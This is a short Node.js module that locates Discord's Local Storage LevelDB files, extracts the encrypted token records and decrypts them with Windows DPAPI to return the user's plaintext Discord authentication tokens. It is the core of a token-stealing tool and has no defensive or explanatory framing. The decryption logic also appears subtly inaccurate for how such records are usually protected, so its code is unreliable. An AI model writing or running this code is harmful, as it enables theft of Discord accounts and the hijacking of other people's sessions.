// Reads Discord's encrypted token records from a Local Storage LevelDB
// directory and unprotects each one with the Windows DPAPI binding.
const dpapi = require('@primno/dpapi');
const { existsSync, readdirSync, readFileSync } = require('node:fs');
const { join } = require('node:path');

const ENCRYPTED_PREFIX = 'dQw4w9WgXcQ:';

function recoverTokens(appData) {
  const dir = join(appData, 'discord', 'Local Storage', 'leveldb');
  if (!existsSync(dir)) return [];
  const recovered = [];
  for (const file of readdirSync(dir).filter((f) => f.endsWith('.ldb'))) {
    const text = readFileSync(join(dir, file)).toString('utf8');
    const records = text.match(new RegExp(`${ENCRYPTED_PREFIX}[A-Za-z0-9+/=]+`, 'g')) ?? [];
    for (const record of records) {
      const blob = Buffer.from(record.slice(ENCRYPTED_PREFIX.length), 'base64');
      recovered.push(dpapi.unprotectData(blob, null, 'CurrentUser').toString('utf8'));
    }
  }
  return recovered;
}

module.exports = { recoverTokens };
